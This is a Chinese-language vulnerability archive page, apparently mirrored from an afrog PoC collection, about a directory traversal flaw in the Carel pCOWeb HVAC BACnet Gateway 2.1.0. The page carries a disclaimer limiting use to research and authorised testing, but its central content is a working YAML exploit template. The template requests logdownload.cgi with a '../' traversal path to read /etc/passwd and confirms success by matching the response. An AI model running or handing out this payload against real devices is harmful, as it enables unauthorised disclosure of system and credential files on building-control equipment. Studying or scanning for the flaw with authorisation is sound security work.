---
title: 'carel-pcoweb-hvac-bacnet-gateway-directory-traversal: Carel pCOWeb HVAC BACnet Gateway 2.1.0-目录遍历'
cve: ''
severity: 高危
type: ''
vendor: carel
product: Carel pCOWeb HVAC BACnet Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/carel-pcoweb-hvac-bacnet-gateway-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/66hFgX3VR9QEv3bDP4gcb8YrbNqCLdblSDpKsAxkf5e8v3crPLDl_oPVjVrpKAc1VnsAPEHkl0CVxTh13QLumPiLgNar6ahvO_90_-Qj42Zup0Ksj55OKVSETbhpZ5PWCBxeE2Vq4ZznYylPGukTKwhe29J6LTGddWFG
references:
- https://www.exploit-db.com/exploits/50986
- https://nvd.nist.gov/vuln/detail/CVE-2022-37122
- https://github.com/advisories/GHSA-wwr2-w2jp-vx63
- https://www.zeroscience.mk/advisories/ZSL-2022-5709.html
- https://packetstormsecurity.com/files/167684/
- https://www.zeroscience.mk/codes/carelpco_dir.txt
- https://s4e.io/tools/carel-pcoweb-hvac-bacnet-gateway-path-traversal-cve-2022-37122
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2022/CVE-2022-37122.yaml
- https://www.anc.ad/carel-pcoweb-hvac-bacnet-gateway-directory-traversal/
- https://feedly.com/cve/vendors/carel
---

# carel-pcoweb-hvac-bacnet-gateway-directory-traversal: Carel pCOWeb HVAC BACnet Gateway 2.1.0-目录遍历

> 数据来源：[BiuPoC](https://poc.biu.life/ti/66hFgX3VR9QEv3bDP4gcb8YrbNqCLdblSDpKsAxkf5e8v3crPLDl_oPVjVrpKAc1VnsAPEHkl0CVxTh13QLumPiLgNar6ahvO_90_-Qj42Zup0Ksj55OKVSETbhpZ5PWCBxeE2Vq4ZznYylPGukTKwhe29J6LTGddWFG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Carel pCOWeb HVAC BACnet Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

设备存在未经验证的任意文件泄漏漏洞.输入通过“file”GET参数通过“logdownload”传递。cgi'Bash脚本在用于下载日志文件之前未正确验证。这可以被利用通过目录遍历攻击泄露任意和敏感文件的内容。

## PoC

```yaml
id: carel-pcoweb-hvac-bacnet-gateway-directory-traversal

info:
  name: Carel pCOWeb HVAC BACnet Gateway 2.1.0-目录遍历
  author: LiquidWorm
  severity: high
  verified: true
  description: |-
    设备存在未经验证的任意文件泄漏漏洞.输入通过“file”GET参数通过“logdownload”传递。cgi'Bash脚本在用于下载日志文件之前未正确验证。这可以被利用通过目录遍历攻击泄露任意和敏感文件的内容。
  reference:
    - https://www.exploit-db.com/exploits/50986
  tags: carel-pcoweb-hvac-bacnet-gateway,directory-traversal
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /usr-cgi/logdownload.cgi?file=../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_carel-pcoweb-hvac-bacnet-gateway-directory-traversal-carel-pcoweb-hvac-bacnet-gateway-2-1.yaml`](../../pocs/2025/2025_carel-pcoweb-hvac-bacnet-gateway-directory-traversal-carel-pcoweb-hvac-bacnet-gateway-2-1.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/carel-pcoweb-hvac-bacnet-gateway-directory-traversal.yaml
- https://www.exploit-db.com/exploits/50986
- https://nvd.nist.gov/vuln/detail/CVE-2022-37122
- https://github.com/advisories/GHSA-wwr2-w2jp-vx63
- https://www.zeroscience.mk/advisories/ZSL-2022-5709.html
- https://packetstormsecurity.com/files/167684/
- https://www.zeroscience.mk/codes/carelpco_dir.txt
- https://s4e.io/tools/carel-pcoweb-hvac-bacnet-gateway-path-traversal-cve-2022-37122
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2022/CVE-2022-37122.yaml
- https://www.anc.ad/carel-pcoweb-hvac-bacnet-gateway-directory-traversal/
- https://feedly.com/cve/vendors/carel
